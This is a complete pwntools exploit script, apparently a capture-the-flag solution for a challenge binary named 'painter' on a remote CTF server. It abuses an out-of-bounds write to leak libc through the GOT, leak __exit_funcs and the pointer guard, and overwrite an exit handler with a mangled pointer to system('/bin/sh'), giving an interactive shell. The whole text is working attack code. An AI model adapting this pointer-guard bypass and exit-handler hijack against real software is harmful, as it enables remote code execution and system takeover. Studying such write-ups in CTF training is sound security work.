from pwn import *

exe = ELF("./painter", checksec=True)
libc = ELF("./libc.so.6", checksec=False)
ld = ELF("./ld-linux-x86-64.so.2", checksec=False)

context.binary = exe

CMD = "ncat --ssl painter-revenge-81299d0ea84a9030.tcp.bytethec.tf 1337"

gdbscript = """
decompiler connect
ida-types sync
"""

args.REMOTE = True
# args.DEBUG = True

ELF.binsh = lambda self: next(self.search(b"/bin/sh\x00"))
ifb = lambda x: int.from_bytes(x, "little")
sb = lambda x: str(x).encode()

ru  = lambda *x, **y: r.recvuntil(*x, **y)
rl  = lambda *x, **y: r.recvline(*x, **y)
rc  = lambda *x, **y: r.recv(*x, **y)
rcn = lambda *x, **y: r.recvn(*x, **y)
sla = lambda *x, **y: r.sendlineafter(*x, **y)
sa  = lambda *x, **y: r.sendafter(*x, **y)
sl  = lambda *x, **y: r.sendline(*x, **y)
sn  = lambda *x, **y: r.send(*x, **y)

def conn():
    global r
    if args.REMOTE:
        r = remote(CMD.split()[-2], int(CMD.split()[-1]), ssl=("--ssl" in CMD))
    elif args.DEBUG:
        r = gdb.debug(exe.path, gdbscript, aslr=False)
    else:
        r = process(exe.path)

def mangle(ptr):
    x = ptr ^ exe.guard
    return ((x << 17) | (x >> 47)) & ((1 << 64) - 1)

def fast_paint(idx, offset, value):
    sla(b"> ", b"2")
    sla(b"canvas: ", sb(idx))

    sla(b"set: ", sb(offset))
    sla(b"Values: ", pack(value))

def leak_libc():
    offset = exe.symbols.gallery - exe.symbols.canvas1
    
    fast_paint(0, offset, exe.got.puts)
    
    sla(b"> ", b"3")
    sla(b"canvas: ", b"0")
    
    libc.address = ifb(rl()[:8]) - libc.symbols.puts
    log.success(f"LEAKED LIBC: {hex(libc.address)}")

def leak_exit_funcs():
    offset = exe.symbols.gallery + 16 - exe.symbols.canvas3
    
    fast_paint(2, offset, libc.address + 0x1e7680)
    
    sla(b"> ", b"3")
    sla(b"canvas: ", b"2")
    
    libc.exit_funcs = ifb(rl()[:8])
    log.success(f"LEAKED __exit_funcs: {hex(libc.exit_funcs)}")
    
def leak_ptr_guard():
    offset = exe.symbols.gallery + 8 - exe.symbols.canvas2

    fast_paint(1, offset, libc.address - 0x2890)

    sla(b"> ", b"3")
    sla(b"canvas: ", b"1")

    exe.guard = ifb(rl().strip())
    log.success(f"LEAKED PTR GUARD: {hex(exe.guard)}")

def write_system():
    offset = exe.symbols.gallery + 24 - exe.symbols.canvas4
    
    fast_paint(3, offset, libc.exit_funcs + 24)
    fast_paint(3, 0, mangle(libc.symbols.system))
    fast_paint(3, 8, libc.binsh())
    
def main():
    conn()

    leak_libc()
    
    leak_exit_funcs()
    leak_ptr_guard()
    
    write_system()
    sla(b"> ", b"99")

    r.interactive()
    r.close()
    
if __name__ == "__main__":
    main()
